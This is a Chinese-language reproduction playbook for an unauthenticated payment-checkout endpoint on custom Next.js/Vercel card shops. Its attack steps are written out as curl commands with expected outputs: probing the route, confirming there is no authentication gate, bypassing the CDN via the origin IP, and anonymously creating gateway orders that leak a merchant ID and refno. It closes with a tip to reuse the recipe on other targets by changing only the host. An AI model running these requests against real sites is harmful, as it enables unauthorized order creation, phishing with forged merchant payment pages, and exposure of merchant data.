# 未鉴权创建第三方支付网关订单（POST /api/payments/checkout）

## 适用面 / 指纹
自研 Next.js + Vercel（或 CF 前置的同类 SPA）电商/卡站，支付域以 `/api/payments/*` 暴露：
- `POST /api/payments/checkout`（卡支付/网关跳转）
- `POST /api/payments/promptpay`（同形兄弟接口）
- `GET  /api/payments/status?refno=...`（状态查询）
- 前台 bundle 里**不引用** `checkout` 路由（说明该路由是给外部/前端其他路径用的，没做前端防护）

判据核心：**字段级校验发生在任何认证检查之前** —— 请求缺 email 时回 `400 A valid email is required.`，而不是 `401 Not authenticated.`。

## 前置条件
- 目标 `443` 出站可达即可；**零账号、零 Cookie、零 Token、零 CSRF**。
- 建议两条通道对照：
  - 直连源站（Vercel anycast 常见 76.76.21.x）：`curl --noproxy '*' --resolve <host>:443:<anycast-ip>`
  - 正常 CDN 通道（Cloudflare 等）
- 本机有 TUN/系统代理时必须 `--noproxy '*'`，否则代理页会造出假 200/假 404。

## 复现步骤

### 0) 路由探测（确认是活路由且只接受 POST）
```bash
H='https://<target>'
curl -sS --noproxy '*' -A "Mozilla/5.0 ... Chrome/131" \
  -X OPTIONS "$H/api/payments/checkout" -D - -o /dev/null
```
期望：
```
HTTP/2 200
allow: POST
content-length: 4
<body>: POST
```
同形接口 `OPTIONS /api/payments/promptpay` 应给同样结果（说明是同一 controller 族）。

### 1) 鉴权门判据：错误输入是否先被字段校验拦下
```bash
curl -sS --noproxy '*' -X POST "$H/api/payments/checkout" \
  -H 'Content-Type: application/json' -d '{}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```
三种输入（无体 / `{}` / `{"email":"not-an-email"}`）**全部**：
```
HTTP/2 400   38B   {"error":"A valid email is required."}
```
> 判据：**没有 401、没有 `Not authenticated.`** ⇒ 写 handler 上没有认证门，字段校验先执行。
> 反证：若出现 401 / 302 到登录页 / 30B 左右 `{"error":"Not authenticated."}`，则本条不成立。

### 2) 主判据：匿名建单并回吐第三方网关参数
```bash
curl -sS --noproxy '*' -X POST "$H/api/payments/checkout" \
  -H 'Content-Type: application/json' \
  -d '{"email":"aaaaaaaa...(可长可短)@x.com"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```
命中响应（200，约 532B）：
```json
{
  "refno": "064291325838",
  "url": "https://payments.paysolutions.asia/payment",
  "fields": {
    "merchantid": "88754417",
    "refno": "064291325838",
    "customeremail": "aaaa...@x.com",
    "productdetail": "WORPT Visa Card",
    "total": "1000.00",
    "lang": "EN",
    "cc": "00"
  }
}
```
可读出的东西：
- **商户号 `merchantid`** —— 第三方支付网关的商户标识泄露
- **`refno`** —— 真实可用的网关交易引用号（服务端生成，非本地拼）
- **`customeremail`** —— 原样取自请求体，请求方完全控制
- `url` —— 指向第三方收单网关的支付页
- `productdetail` / `total` —— 服务端固定（本目标 `total` 恒为 1000.00，**未被证明可控**）

### 3) 只读复核（可选，避免误判为订单枚举泄露）
```bash
curl -sS --noproxy '*' "$H/api/payments/status?refno=064291325838"
#   -> 200 {"paid":false}
curl -sS --noproxy '*' "$H/api/payments/status?refno=<随机数字>"
#   -> 200 {"paid":false}   ← 与真实 refno 不可区分，不构成订单枚举
```

## 常见失败原因 / 排除法
| 现象 | 含义 |
|---|---|
| `OPTIONS` 回 404 / 回 index.html（软404） | 路由不在该前缀，先从前端 bundle grep `payments`、`checkout`、`refno` 找真实路径 |
| POST 回 `401` / `{"error":"Not authenticated."}` | 鉴权门存在，本条不成立，转去打其它子功能 |
| 回 400 但文案不是 email 相关 | 换了 schema（可能是 `productId`/`planId` 必填），按报错逐字段补 |
| 只有 200 但 body 是 HTML | 打到 SPA catch-all，需要加 `Accept: application/json`，或换源站直连 |
| 走代理后全部 4xx/HTML | 代理污染，必须 `--noproxy '*'` |
| `X-HTTP-Method-Override: GET` / `?_method=GET` 无变化 | 方法覆盖在本实现未消费，不是绕过点 |

## 危害定性与边界（如实）
- **成立**：匿名可无限次驱动服务端向第三方支付网关创建订单，泄露 merchantid 与可用 refno，`customeremail` 可任意伪造 ⇒ 可被用于钓鱼（伪造「官方商户」发起的支付页 + 任意收件邮箱前缀）、刷单/噪声订单、商户号信息泄露。
- **未证明**：`total` 金额、收款地址/回调、`productdetail` 是否可由请求体控制。若后续证实 `total` 或回调/收款字段可控 ⇒ 升级为资金篡改（Critical），否则按 **High（未授权写接口）** 收敛。
- 测试纪律：只建 1 单取证，不去第三方网关实际付款，不猜测/复用他人 refno。

## 同类复用提示
该形态在自研代充/卡站里反复出现：`POST /api/{payment,payments,orders}/checkout` 缺少 session 校验但保留字段校验。换目标时只改 `H` 与路径，判据不变：**400 字段错误 vs 401 未认证，一字之差定性天壤**。
